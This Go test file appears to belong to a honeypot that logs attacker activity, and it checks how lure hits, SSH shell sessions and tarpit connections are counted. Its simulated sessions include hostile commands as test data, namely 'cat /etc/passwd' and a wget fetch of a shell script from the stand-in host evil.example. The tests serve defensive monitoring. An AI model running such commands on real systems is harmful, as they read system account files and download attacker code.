package main

import "testing"

func shellLine(status, cmd string) string {
	return `{"event":{"Protocol":"SSH","SourceIp":"5.5.5.5","Status":"` + status + `","ID":"s1","Command":"` + cmd + `","CommandOutput":"ok"}}`
}

func TestMissDoesNotProfile(t *testing.T) {
	b := testBrain(t)
	feed, xp := len(b.S.Feed), b.game().XP
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"miss","ip":"9.9.9.9","action":"path","detail":"/phpmyadmin/"}`)
	if b.wk.Misses["/phpmyadmin/"] != 1 {
		t.Fatalf("miss not counted: %v", b.wk.Misses)
	}
	if b.findProfile("9.9.9.9") != nil {
		t.Fatal("a miss created a profile")
	}
	if len(b.S.Feed) != feed || b.game().XP != xp {
		t.Fatal("a miss reached the feed or the game")
	}
}

func TestLureHit(t *testing.T) {
	b := testBrain(t)
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"wp","ip":"8.8.4.4","action":"login","detail":"admin / admin (try 1)"}`)
	if tw := b.wk.Traps["wp"]; tw == nil || tw.Hits != 1 {
		t.Fatalf("got %+v", b.wk.Traps)
	}
}

func TestShellSession(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(shellLine("Start", ""))
	b.onShell(shellLine("Interaction", "uname -a"))
	b.onShell(shellLine("Interaction", "cat /etc/passwd"))
	b.onShell(shellLine("End", ""))
	w := b.wk
	if w.Sessions != 1 || len(w.SessionCmds) != 1 || w.SessionCmds[0] != 2 {
		t.Fatalf("sessions %d cmds %v", w.Sessions, w.SessionCmds)
	}
	if w.LastCmds["cat /etc/passwd"] != 1 || w.Cmds["uname -a"] != 1 {
		t.Fatalf("last %v cmds %v", w.LastCmds, w.Cmds)
	}
}

func TestShellDownloadHost(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(shellLine("Start", ""))
	b.onShell(shellLine("Interaction", "wget http://evil.example/x.sh"))
	if b.wk.Samples["host"]["evil.example"] != 1 {
		t.Fatalf("got %v", b.wk.Samples)
	}
}

func TestTarpitSeconds(t *testing.T) {
	b := testBrain(t)
	b.onTarpit("ACCEPT host=7.7.7.7 port=5555 n=1/4096 visit=1 interval=10s")
	b.onTarpit("CLOSE host=7.7.7.7 port=5555 time=42.000 bytes=100 visit=1")
	tw := b.wk.Traps["tarpit"]
	if tw == nil || tw.Hits != 1 || tw.Seconds != 42 || b.wk.Conns != 1 {
		t.Fatalf("got %+v conns %d", tw, b.wk.Conns)
	}
}
